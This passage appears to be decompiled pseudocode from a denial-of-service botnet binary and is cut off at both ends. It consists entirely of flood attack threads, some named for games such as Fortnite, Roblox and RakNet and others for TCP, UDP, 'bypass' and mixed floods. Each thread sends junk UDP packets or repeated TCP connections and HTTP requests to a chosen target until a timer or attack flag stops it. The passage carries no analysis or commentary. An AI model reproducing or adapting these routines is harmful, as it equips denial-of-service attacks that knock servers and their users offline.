  iVar3 = inet_aton((char *)(param_1 + 9),&local_5c);
  if (iVar3 == 0) {
    local_5c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x2703;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_58.sa_data[0] = '\0';
    local_58.sa_data[1] = '\0';
    local_58.sa_data[2] = '\0';
    local_58.sa_data[3] = '\0';
    local_58.sa_data[4] = '\0';
    local_58.sa_data[5] = '\0';
    local_58.sa_family = 2;
    local_58.sa_data[6] = '\0';
    local_58.sa_data[7] = '\0';
    local_58.sa_data[8] = '\0';
    local_58.sa_data[9] = '\0';
    local_58.sa_data[10] = '\0';
    local_58.sa_data[0xb] = '\0';
    local_58.sa_data[0xc] = '\0';
    local_58.sa_data[0xd] = '\0';
    local_58.sa_data._0_2_ = htons(__hostshort);
    local_34 = 0x4030201;
    local_58.sa_data[2] = (undefined1)local_5c.s_addr;
    local_58.sa_data[3] = local_5c.s_addr._1_1_;
    local_58.sa_data[4] = local_5c.s_addr._2_1_;
    local_58.sa_data[5] = local_5c.s_addr._3_1_;
    local_3c = 0x74696e69335354;
    tVar4 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar5 = time((time_t *)0x0);
      if (iVar1 + tVar4 <= tVar5) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      sendto(iVar3,&local_3c,0xc,0,&local_58,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: rust_flood_thread @ 00101bb0
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined8 rust_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  time_t tVar4;
  time_t tVar5;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_5c;
  sockaddr local_58;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined1 local_38;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_5c);
  if (iVar3 == 0) {
    local_5c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x6d6f;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_58.sa_data[0] = '\0';
    local_58.sa_data[1] = '\0';
    local_58.sa_data[2] = '\0';
    local_58.sa_data[3] = '\0';
    local_58.sa_data[4] = '\0';
    local_58.sa_data[5] = '\0';
    local_58.sa_family = 2;
    local_58.sa_data[6] = '\0';
    local_58.sa_data[7] = '\0';
    local_58.sa_data[8] = '\0';
    local_58.sa_data[9] = '\0';
    local_58.sa_data[10] = '\0';
    local_58.sa_data[0xb] = '\0';
    local_58.sa_data[0xc] = '\0';
    local_58.sa_data[0xd] = '\0';
    local_58.sa_data._0_2_ = htons(__hostshort);
    local_38 = 5;
    local_48 = DAT_00115390;
    uStack_40 = _DAT_00115398;
    local_58.sa_data[2] = (undefined1)local_5c.s_addr;
    local_58.sa_data[3] = local_5c.s_addr._1_1_;
    local_58.sa_data[4] = local_5c.s_addr._2_1_;
    local_58.sa_data[5] = local_5c.s_addr._3_1_;
    tVar4 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar5 = time((time_t *)0x0);
      if (iVar1 + tVar4 <= tVar5) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      sendto(iVar3,&local_48,0x11,0,&local_58,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: raknet_flood_thread @ 00101d10
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined8 raknet_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  time_t tVar4;
  time_t tVar5;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_6c;
  sockaddr local_68;
  undefined8 local_58;
  undefined8 uStack_50;
  undefined8 local_48;
  undefined8 local_40;
  undefined1 local_38;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_6c);
  if (iVar3 == 0) {
    local_6c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x4abc;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_68.sa_data[0] = '\0';
    local_68.sa_data[1] = '\0';
    local_68.sa_data[2] = '\0';
    local_68.sa_data[3] = '\0';
    local_68.sa_data[4] = '\0';
    local_68.sa_data[5] = '\0';
    local_68.sa_family = 2;
    local_68.sa_data[6] = '\0';
    local_68.sa_data[7] = '\0';
    local_68.sa_data[8] = '\0';
    local_68.sa_data[9] = '\0';
    local_68.sa_data[10] = '\0';
    local_68.sa_data[0xb] = '\0';
    local_68.sa_data[0xc] = '\0';
    local_68.sa_data[0xd] = '\0';
    local_68.sa_data._0_2_ = htons(__hostshort);
    local_48 = 1;
    local_40 = 0;
    local_68.sa_data[2] = (undefined1)local_6c.s_addr;
    local_68.sa_data[3] = local_6c.s_addr._1_1_;
    local_68.sa_data[4] = local_6c.s_addr._2_1_;
    local_68.sa_data[5] = local_6c.s_addr._3_1_;
    local_38 = 0;
    local_58 = DAT_00115390;
    uStack_50 = _DAT_00115398;
    tVar4 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar5 = time((time_t *)0x0);
      if (iVar1 + tVar4 <= tVar5) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      sendto(iVar3,&local_58,0x21,0,&local_68,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: tcp_flood_thread @ 00101e90
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined8 tcp_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  time_t tVar3;
  time_t tVar4;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_5c;
  undefined8 local_58;
  undefined8 uStack_50;
  sockaddr local_48;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = inet_aton((char *)(param_1 + 9),&local_5c);
  if (iVar1 == 0) {
    local_5c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  tVar3 = time((time_t *)0x0);
  iVar1 = param_1[0x2a];
  do {
    tVar4 = time((time_t *)0x0);
    if (iVar1 + tVar3 <= tVar4) {
LAB_00101f39:
      free(param_1);
      if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
        return 0;
      }
                    /* WARNING: Subroutine does not return */
      __stack_chk_fail();
    }
    iVar2 = *param_1;
    pthread_mutex_lock((pthread_mutex_t *)attack_lock);
    if ((attack_running == 0) || (iVar2 != current_attack_id)) {
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      goto LAB_00101f39;
    }
    pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
    iVar2 = socket(2,1,0);
    if (-1 < iVar2) {
      local_48.sa_data[0] = '\0';
      local_48.sa_data[1] = '\0';
      local_48.sa_data[2] = '\0';
      local_48.sa_data[3] = '\0';
      local_48.sa_data[4] = '\0';
      local_48.sa_data[5] = '\0';
      local_48.sa_family = 2;
      local_48.sa_data[6] = '\0';
      local_48.sa_data[7] = '\0';
      local_48.sa_data[8] = '\0';
      local_48.sa_data[9] = '\0';
      local_48.sa_data[10] = '\0';
      local_48.sa_data[0xb] = '\0';
      local_48.sa_data[0xc] = '\0';
      local_48.sa_data[0xd] = '\0';
      local_48.sa_data._0_2_ = htons(__hostshort);
      local_58 = _DAT_001153a0;
      uStack_50 = _UNK_001153a8;
      local_48.sa_data[2] = (undefined1)local_5c.s_addr;
      local_48.sa_data[3] = local_5c.s_addr._1_1_;
      local_48.sa_data[4] = local_5c.s_addr._2_1_;
      local_48.sa_data[5] = local_5c.s_addr._3_1_;
      setsockopt(iVar2,1,0x15,&local_58,0x10);
      connect(iVar2,&local_48,0x10);
      close(iVar2);
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: pps_flood_thread @ 00102010
// ---------------------------------------------------------

undefined8 pps_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  time_t tVar5;
  time_t tVar6;
  undefined1 *puVar7;
  undefined1 *puVar8;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_8c;
  sockaddr local_88;
  undefined1 local_78 [64];
  undefined1 local_38 [8];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_8c);
  if (iVar3 == 0) {
    local_8c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x50;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_88.sa_data[0] = '\0';
    local_88.sa_data[1] = '\0';
    local_88.sa_data[2] = '\0';
    local_88.sa_data[3] = '\0';
    local_88.sa_data[4] = '\0';
    local_88.sa_data[5] = '\0';
    local_88.sa_family = 2;
    local_88.sa_data[6] = '\0';
    local_88.sa_data[7] = '\0';
    local_88.sa_data[8] = '\0';
    local_88.sa_data[9] = '\0';
    local_88.sa_data[10] = '\0';
    local_88.sa_data[0xb] = '\0';
    local_88.sa_data[0xc] = '\0';
    local_88.sa_data[0xd] = '\0';
    local_88.sa_data._0_2_ = htons(__hostshort);
    local_88.sa_data[2] = (undefined1)local_8c.s_addr;
    local_88.sa_data[3] = local_8c.s_addr._1_1_;
    local_88.sa_data[4] = local_8c.s_addr._2_1_;
    local_88.sa_data[5] = local_8c.s_addr._3_1_;
    puVar7 = local_78;
    do {
      puVar8 = puVar7 + 1;
      uVar4 = xorshift32_state ^ xorshift32_state << 0xd;
      uVar4 = uVar4 >> 0x11 ^ uVar4;
      xorshift32_state = uVar4 << 5 ^ uVar4;
      *puVar7 = (char)xorshift32_state;
      puVar7 = puVar8;
    } while (local_38 != puVar8);
    tVar5 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar6 = time((time_t *)0x0);
      if (iVar1 + tVar5 <= tVar6) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      sendto(iVar3,local_78,0x40,0,&local_88,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: udp_flood_thread @ 001021e0
// ---------------------------------------------------------

undefined8 udp_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  time_t tVar5;
  time_t tVar6;
  undefined1 *puVar7;
  undefined1 *puVar8;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_44c;
  sockaddr local_448;
  undefined1 local_438 [1024];
  undefined1 local_38 [8];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_44c);
  if (iVar3 == 0) {
    local_44c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_448.sa_data[0] = '\0';
    local_448.sa_data[1] = '\0';
    local_448.sa_data[2] = '\0';
    local_448.sa_data[3] = '\0';
    local_448.sa_data[4] = '\0';
    local_448.sa_data[5] = '\0';
    local_448.sa_family = 2;
    local_448.sa_data[6] = '\0';
    local_448.sa_data[7] = '\0';
    local_448.sa_data[8] = '\0';
    local_448.sa_data[9] = '\0';
    local_448.sa_data[10] = '\0';
    local_448.sa_data[0xb] = '\0';
    local_448.sa_data[0xc] = '\0';
    local_448.sa_data[0xd] = '\0';
    local_448.sa_data._0_2_ = htons(__hostshort);
    local_448.sa_data[2] = (undefined1)local_44c.s_addr;
    local_448.sa_data[3] = local_44c.s_addr._1_1_;
    local_448.sa_data[4] = local_44c.s_addr._2_1_;
    local_448.sa_data[5] = local_44c.s_addr._3_1_;
    puVar7 = local_438;
    do {
      puVar8 = puVar7 + 1;
      uVar4 = xorshift32_state ^ xorshift32_state << 0xd;
      uVar4 = uVar4 >> 0x11 ^ uVar4;
      xorshift32_state = uVar4 << 5 ^ uVar4;
      *puVar7 = (char)xorshift32_state;
      puVar7 = puVar8;
    } while (local_38 != puVar8);
    tVar5 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar6 = time((time_t *)0x0);
      if (iVar1 + tVar5 <= tVar6) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      sendto(iVar3,local_438,0x400,0,&local_448,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: udpbypass_thread @ 001023a0
// ---------------------------------------------------------

undefined8 udpbypass_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  time_t tVar5;
  time_t tVar6;
  long *plVar7;
  long *plVar8;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_5bc;
  sockaddr local_5b8;
  long local_5a8 [175];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_5bc);
  if (iVar3 == 0) {
    local_5bc.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_5b8.sa_data[0] = '\0';
    local_5b8.sa_data[1] = '\0';
    local_5b8.sa_data[2] = '\0';
    local_5b8.sa_data[3] = '\0';
    local_5b8.sa_data[4] = '\0';
    local_5b8.sa_data[5] = '\0';
    local_5b8.sa_family = 2;
    local_5b8.sa_data[6] = '\0';
    local_5b8.sa_data[7] = '\0';
    local_5b8.sa_data[8] = '\0';
    local_5b8.sa_data[9] = '\0';
    local_5b8.sa_data[10] = '\0';
    local_5b8.sa_data[0xb] = '\0';
    local_5b8.sa_data[0xc] = '\0';
    local_5b8.sa_data[0xd] = '\0';
    local_5b8.sa_data._0_2_ = htons(__hostshort);
    local_5b8.sa_data[2] = (undefined1)local_5bc.s_addr;
    local_5b8.sa_data[3] = local_5bc.s_addr._1_1_;
    local_5b8.sa_data[4] = local_5bc.s_addr._2_1_;
    local_5b8.sa_data[5] = local_5bc.s_addr._3_1_;
    plVar7 = local_5a8;
    do {
      plVar8 = (long *)((long)plVar7 + 1);
      uVar4 = xorshift32_state ^ xorshift32_state << 0xd;
      uVar4 = uVar4 >> 0x11 ^ uVar4;
      xorshift32_state = uVar4 << 5 ^ uVar4;
      *(char *)plVar7 = (char)xorshift32_state;
      plVar7 = plVar8;
    } while (&local_30 != plVar8);
    tVar5 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar6 = time((time_t *)0x0);
      if (iVar1 + tVar5 <= tVar6) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      uVar4 = xorshift32_state << 0xd ^ xorshift32_state;
      uVar4 = uVar4 >> 0x11 ^ uVar4;
      xorshift32_state = uVar4 << 5 ^ uVar4;
      local_5a8[0]._0_1_ = (undefined1)xorshift32_state;
      sendto(iVar3,local_5a8,0x578,0,&local_5b8,0x10);
    }
    close(iVar3);
  }
  free(param_1);
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: fortnite_flood_thread @ 00102590
// ---------------------------------------------------------

undefined8 fortnite_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  time_t tVar4;
  time_t tVar5;
  void *__buf;
  uint uVar6;
  uint16_t __hostshort;
  long lVar7;
  uint uVar8;
  long in_FS_OFFSET;
  in_addr local_5c;
  sockaddr local_58;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_5c);
  if (iVar3 == 0) {
    local_5c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 9000;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_58.sa_data[0] = '\0';
    local_58.sa_data[1] = '\0';
    local_58.sa_data[2] = '\0';
    local_58.sa_data[3] = '\0';
    local_58.sa_data[4] = '\0';
    local_58.sa_data[5] = '\0';
    local_58.sa_family = 2;
    local_58.sa_data[6] = '\0';
    local_58.sa_data[7] = '\0';
    local_58.sa_data[8] = '\0';
    local_58.sa_data[9] = '\0';
    local_58.sa_data[10] = '\0';
    local_58.sa_data[0xb] = '\0';
    local_58.sa_data[0xc] = '\0';
    local_58.sa_data[0xd] = '\0';
    local_58.sa_data._0_2_ = htons(__hostshort);
    local_58.sa_data[2] = (undefined1)local_5c.s_addr;
    local_58.sa_data[3] = local_5c.s_addr._1_1_;
    local_58.sa_data[4] = local_5c.s_addr._2_1_;
    local_58.sa_data[5] = local_5c.s_addr._3_1_;
    tVar4 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar5 = time((time_t *)0x0);
      if (tVar4 + iVar1 <= tVar5) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      uVar6 = xorshift32_state << 0xd ^ xorshift32_state;
      uVar6 = uVar6 >> 0x11 ^ uVar6;
      uVar6 = uVar6 << 5 ^ uVar6;
      uVar8 = uVar6 % 0x28b + 0x96;
      xorshift32_state = uVar6;
      __buf = (void *)malloc();
      if (__buf != (void *)0x0) {
        lVar7 = 0;
        do {
          uVar6 = uVar6 << 0xd ^ uVar6;
          uVar6 = uVar6 >> 0x11 ^ uVar6;
          uVar6 = uVar6 << 5 ^ uVar6;
          *(char *)((long)__buf + lVar7) = (char)uVar6;
          lVar7 = lVar7 + 1;
        } while ((int)lVar7 < (int)uVar8);
        xorshift32_state = uVar6;
        sendto(iVar3,__buf,(ulong)uVar8,0,&local_58,0x10);
        free();
      }
    }
    close(iVar3);
  }
  free(param_1);
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: mix_flood_thread @ 001027a0
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined8 mix_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  time_t tVar6;
  time_t tVar7;
  undefined1 *puVar8;
  undefined1 *puVar9;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_45c;
  undefined8 local_458;
  undefined8 uStack_450;
  sockaddr local_448;
  undefined1 local_438 [1024];
  undefined1 local_38 [8];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar2 = inet_aton((char *)(param_1 + 9),&local_45c);
  if (iVar2 == 0) {
    local_45c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  iVar2 = socket(2,2,0);
  local_448.sa_data[0] = '\0';
  local_448.sa_data[1] = '\0';
  local_448.sa_data[2] = '\0';
  local_448.sa_data[3] = '\0';
  local_448.sa_data[4] = '\0';
  local_448.sa_data[5] = '\0';
  local_448.sa_family = 2;
  local_448.sa_data[6] = '\0';
  local_448.sa_data[7] = '\0';
  local_448.sa_data[8] = '\0';
  local_448.sa_data[9] = '\0';
  local_448.sa_data[10] = '\0';
  local_448.sa_data[0xb] = '\0';
  local_448.sa_data[0xc] = '\0';
  local_448.sa_data[0xd] = '\0';
  local_448.sa_data._0_2_ = htons(__hostshort);
  local_448.sa_data[2] = (undefined1)local_45c.s_addr;
  local_448.sa_data[3] = local_45c.s_addr._1_1_;
  local_448.sa_data[4] = local_45c.s_addr._2_1_;
  local_448.sa_data[5] = local_45c.s_addr._3_1_;
  puVar8 = local_438;
  do {
    puVar9 = puVar8 + 1;
    uVar3 = xorshift32_state ^ xorshift32_state << 0xd;
    uVar3 = uVar3 >> 0x11 ^ uVar3;
    xorshift32_state = uVar3 << 5 ^ uVar3;
    *puVar8 = (char)xorshift32_state;
    puVar8 = puVar9;
  } while (puVar9 != local_38);
  tVar6 = time((time_t *)0x0);
  iVar1 = param_1[0x2a];
  do {
    tVar7 = time((time_t *)0x0);
    if (iVar1 + tVar6 <= tVar7) {
LAB_001028fb:
      if (-1 < iVar2) {
        close(iVar2);
      }
      free(param_1);
      if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
        return 0;
      }
                    /* WARNING: Subroutine does not return */
      __stack_chk_fail();
    }
    iVar4 = *param_1;
    pthread_mutex_lock((pthread_mutex_t *)attack_lock);
    if ((attack_running == 0) || (iVar4 != current_attack_id)) {
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      goto LAB_001028fb;
    }
    pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
    if (-1 < iVar2) {
      sendto(iVar2,local_438,0x400,0,&local_448,0x10);
    }
    iVar4 = socket(2,1,0);
    if (-1 < iVar4) {
      local_458 = _DAT_001153a0;
      uStack_450 = _UNK_001153a8;
      setsockopt(iVar4,1,0x15,&local_458,0x10);
      iVar5 = connect(iVar4,&local_448,0x10);
      if (iVar5 == 0) {
        send(iVar4,"GET / HTTP/1.1\r\n\r\n",0x12,0x4000);
      }
      close(iVar4);
    }
  } while( true );
}


// ---------------------------------------------------------
// Function: roblox_flood_thread @ 001029f0
// ---------------------------------------------------------

undefined8 roblox_flood_thread(int *param_1)

{
  int iVar1;
  int iVar2;
  int iVar3;
  time_t tVar4;
  time_t tVar5;
  undefined8 *__buf;
  uint uVar6;
  uint16_t __hostshort;
  long lVar7;
  uint uVar8;
  long in_FS_OFFSET;
  in_addr local_5c;
  sockaddr local_58;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar3 = inet_aton((char *)(param_1 + 9),&local_5c);
  if (iVar3 == 0) {
    local_5c.s_addr = inet_addr("127.0.0.1");
  }
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  iVar3 = socket(2,2,0);
  if (-1 < iVar3) {
    local_58.sa_data[0] = '\0';
    local_58.sa_data[1] = '\0';
    local_58.sa_data[2] = '\0';
    local_58.sa_data[3] = '\0';
    local_58.sa_data[4] = '\0';
    local_58.sa_data[5] = '\0';
    local_58.sa_family = 2;
    local_58.sa_data[6] = '\0';
    local_58.sa_data[7] = '\0';
    local_58.sa_data[8] = '\0';
    local_58.sa_data[9] = '\0';
    local_58.sa_data[10] = '\0';
    local_58.sa_data[0xb] = '\0';
    local_58.sa_data[0xc] = '\0';
    local_58.sa_data[0xd] = '\0';
    local_58.sa_data._0_2_ = htons(__hostshort);
    local_58.sa_data[2] = (undefined1)local_5c.s_addr;
    local_58.sa_data[3] = local_5c.s_addr._1_1_;
    local_58.sa_data[4] = local_5c.s_addr._2_1_;
    local_58.sa_data[5] = local_5c.s_addr._3_1_;
    tVar4 = time((time_t *)0x0);
    iVar1 = param_1[0x2a];
    while( true ) {
      tVar5 = time((time_t *)0x0);
      if (tVar4 + iVar1 <= tVar5) break;
      iVar2 = *param_1;
      pthread_mutex_lock((pthread_mutex_t *)attack_lock);
      if ((attack_running == 0) || (iVar2 != current_attack_id)) {
        pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
        break;
      }
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      uVar6 = xorshift32_state << 0xd ^ xorshift32_state;
      uVar6 = uVar6 >> 0x11 ^ uVar6;
      uVar6 = uVar6 << 5 ^ uVar6;
      uVar8 = uVar6 % 0x28b + 0x96;
      xorshift32_state = uVar6;
      __buf = (undefined8 *)malloc();
      if (__buf != (undefined8 *)0x0) {
        lVar7 = 0xc;
        *__buf = DAT_00115390;
        *(undefined4 *)(__buf + 1) = DAT_00115398;
        do {
          uVar6 = uVar6 << 0xd ^ uVar6;
          uVar6 = uVar6 >> 0x11 ^ uVar6;
          uVar6 = uVar6 << 5 ^ uVar6;
          *(char *)((long)__buf + lVar7) = (char)uVar6;
          lVar7 = lVar7 + 1;
        } while ((int)lVar7 < (int)uVar8);
        xorshift32_state = uVar6;
        sendto(iVar3,__buf,(ulong)uVar8,0,&local_58,0x10);
        free();
      }
    }
    close(iVar3);
  }
  free(param_1);
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return 0;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: priv_flood_thread @ 00102c20
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined8 priv_flood_thread(int *param_1)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int iVar4;
  time_t tVar5;
  time_t tVar6;
  ssize_t sVar7;
  undefined1 *puVar8;
  undefined1 *puVar9;
  uint16_t __hostshort;
  long in_FS_OFFSET;
  in_addr local_650;
  undefined4 local_64c;
  undefined8 local_648;
  undefined8 uStack_640;
  sockaddr local_638;
  undefined1 local_628 [1500];
  undefined1 local_4c [12];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = inet_aton((char *)(param_1 + 9),&local_650);
  if (iVar1 == 0) {
    local_650.s_addr = inet_addr("127.0.0.1");
  }
  puVar8 = local_628;
  __hostshort = *(uint16_t *)(param_1 + 0x29);
  if (*(uint16_t *)(param_1 + 0x29) == 0) {
    __hostshort = 0x1bb;
  }
  do {
    puVar9 = puVar8 + 1;
    uVar2 = xorshift32_state ^ xorshift32_state << 0xd;
    uVar2 = uVar2 >> 0x11 ^ uVar2;
    xorshift32_state = uVar2 << 5 ^ uVar2;
    *puVar8 = (char)xorshift32_state;
    puVar8 = puVar9;
  } while (puVar9 != local_4c);
  tVar5 = time((time_t *)0x0);
  iVar1 = param_1[0x2a];
  do {
    tVar6 = time((time_t *)0x0);
    if (iVar1 + tVar5 <= tVar6) {
LAB_00102d49:
      free(param_1);
      if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
        __stack_chk_fail();
      }
      return 0;
    }
    iVar3 = *param_1;
    pthread_mutex_lock((pthread_mutex_t *)attack_lock);
    if ((attack_running == 0) || (iVar3 != current_attack_id)) {
      pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
      goto LAB_00102d49;
    }
    pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
    iVar3 = socket(2,1,0);
    if (-1 < iVar3) {
      local_638.sa_data[0] = '\0';
      local_638.sa_data[1] = '\0';
